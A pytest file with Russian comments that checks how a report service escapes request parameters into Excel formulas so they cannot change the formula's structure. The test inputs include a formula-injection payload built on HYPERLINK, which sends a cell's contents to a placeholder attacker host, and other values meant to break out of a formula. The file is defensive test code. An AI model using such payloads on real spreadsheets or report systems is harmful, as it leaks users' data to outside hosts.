"""Подстановка параметров запроса в формулы Excel (`kind == "formula"`): значение не может изменить структуру формулы.

Формулу пишет автор шаблона и защищать её от Formula Injection нельзя, но параметр приходит из тела запроса формирования отчёта
(доступного роли viewer). Поэтому значение попадает в формулу только как литерал Excel: число — числом, строка — в кавычках с
удвоением `"`, внутри строкового литерала шаблона — с тем же удвоением. Запуск: pytest backend/tests/test_report_formula_params.py -v
"""

from __future__ import annotations

import openpyxl
import pytest
from app.services.report_formula import substitute_formula_params
from app.services.report_grid import build_xlsx_grid
from sqlalchemy import create_engine
from sqlalchemy.orm import sessionmaker

from app.models import Base

BOMB = '5)+HYPERLINK("http://evil.example/?"&A1,"клик")+SUM(A1'


@pytest.mark.parametrize(
    ("template", "params", "expected"),
    [
        ("=SUM(A1:A{{n}})", {"n": 5}, "=SUM(A1:A5)"),
        ("=SUM(A1:A{{n}})", {"n": "5"}, "=SUM(A1:A5)"),
        ("=INDEX(A:A,{{n}})", {"n": 2.5}, "=INDEX(A:A,2.5)"),
        ("=IF({{flag}},1,0)", {"flag": True}, "=IF(TRUE,1,0)"),
        ('=IF({{x}}="","пусто",1)', {}, '=IF(""="","пусто",1)'),
        ("=COUNTIF(A:A,{{name}})", {"name": 'a"b'}, '=COUNTIF(A:A,"a""b")'),
        ('="Организация: {{org}}"', {"org": 'ООО "Ромашка"'}, '="Организация: ООО ""Ромашка"""'),
    ],
)
def test_values_become_excel_literals(template, params, expected):
    assert substitute_formula_params(template, params) == expected


@pytest.mark.parametrize("value", [BOMB, ")", '"', "&", ";", "\n", "5; DROP", "'", "=1+1", "1)+(1", '"&A1&"', '""&A1'])
def test_breaking_value_does_not_change_the_structure_outside_a_literal(value):
    result = substitute_formula_params("=SUM(A1:A{{n}})+1", {"n": value})
    # Значение целиком лежит в одном строковом литерале, а остальная формула осталась такой, как написал автор шаблона.
    literal = '"' + value.replace('"', '""') + '"'
    assert result.replace(literal, "<v>") == "=SUM(A1:A<v>)+1"


@pytest.mark.parametrize("value", [BOMB, '"&A1&"', '""', '"', 'a"b"c'])
def test_breaking_value_does_not_leave_a_template_literal(value):
    result = substitute_formula_params('="Организация: {{org}}"&A1', {"org": value})
    escaped = value.replace('"', '""')
    assert result == f'="Организация: {escaped}"&A1'


def test_long_value_is_split_into_literals_shorter_than_the_excel_limit():
    value = "я" * 700
    result = substitute_formula_params("=LEN({{x}})", {"x": value})
    parts = result[len("=LEN(") : -1].strip("()").split("&")
    assert len(parts) >= 4
    assert all(len(part.strip('"')) <= 255 for part in parts)
    assert "".join(part.strip('"') for part in parts) == value


def test_long_value_inside_a_template_literal_stays_in_one_expression():
    value = "ы" * 600
    result = substitute_formula_params('="Итого: {{x}}!"', {"x": value})
    assert result.startswith('="') and result.endswith('!"')
    parts = result[2:-1].split('"&"')
    assert len(parts) >= 3
    assert all(len(part) <= 255 for part in parts)
    assert "".join(parts) == "Итого: " + value + "!"


def test_template_without_tokens_is_unchanged():
    assert substitute_formula_params("=SUM(A1:A3)", {"n": 1}) == "=SUM(A1:A3)"


def test_service_date_tokens_are_string_literals():
    result = substitute_formula_params('=TEXT({{report_date}},"@")', {})
    assert result.startswith('=TEXT("') and result.count("{{") == 0


def test_end_to_end_the_generated_xlsx_keeps_one_formula(tmp_path):
    engine = create_engine("sqlite://")
    Base.metadata.create_all(engine)
    with sessionmaker(bind=engine)() as session:
        config = {
            "sheets": [
                {
                    "title": "Лист1",
                    "columns": [{"width": 10}, {"width": 10}],
                    "rows": [
                        {"height": 18, "repeat": False, "cells": [{"col": 0, "kind": "static", "text": "5"}]},
                        {"height": 18, "repeat": False, "cells": [{"col": 1, "kind": "formula", "text": "SUM(A1:A{{n}})"}]},
                    ],
                }
            ]
        }
        path = build_xlsx_grid(session, config, tmp_path, template_name="Т1", params={"n": BOMB})
    value = openpyxl.load_workbook(path)["Лист1"]["B2"].value
    literal = '"' + BOMB.replace('"', '""') + '"'
    assert value == f"=SUM(A1:A{literal})"
